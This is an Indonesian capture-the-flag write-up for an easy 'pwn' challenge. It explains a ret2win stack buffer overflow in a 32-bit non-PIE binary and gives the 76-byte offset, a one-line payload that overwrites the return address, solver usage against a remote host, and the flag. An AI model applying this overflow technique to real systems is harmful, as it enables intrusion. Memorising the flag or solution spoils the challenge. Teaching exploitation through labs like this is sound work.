# Gimme the Flag — writeup

**Kategori:** pwn
**Tingkat kesulitan:** easy (100)
**Vuln:** ret2win (Buffer Overflow)

---

## Ringkasan

Program 32-bit statis (no PIE). Input dibaca ke `char name[64]` pakai
`fgets(name, 200, stdin)` → overflow. Ada fungsi `win()` yang mencetak flag,
tapi tidak pernah dipanggil normal.

Karena no PIE, alamat `win()` selalu sama → tinggal timpa return address
saved EIP dengan alamat `win()` (ret2win).

## Langkah-langkah

1. Cek binary:

   ```bash
   file gimme-the-flag        # ELF 32-bit, statically linked
   checksec gimme-the-flag    # No PIE
   nm gimme-the-flag | grep win   # dapat alamat win()
   ```

   Catatan: binary di-compile dengan `-fno-stack-protector`, jadi tanpa
   stack canary (checksec kadang false-positive "canary" karena binary
   static menyertakan libc).

2. Source di `dist/` jelas: `char name[64]` tapi `fgets(name, 200, stdin)`.

3. Offset ke saved EIP = **76** (ditemukan pakai cyclic). Payload:

   ```python
   payload = b"A" * 76 + p32(win_addr)
   ```

4. Kirim → return address jadi `win()` → flag tercetak.

## PoC

```bash
python3 solve.py local        # tes binary lokal
python3 solve.py HOST 13371   # serang remote
```

## Flag

```
LKS{g1mm3_th3_fl4g_pl34s3}
```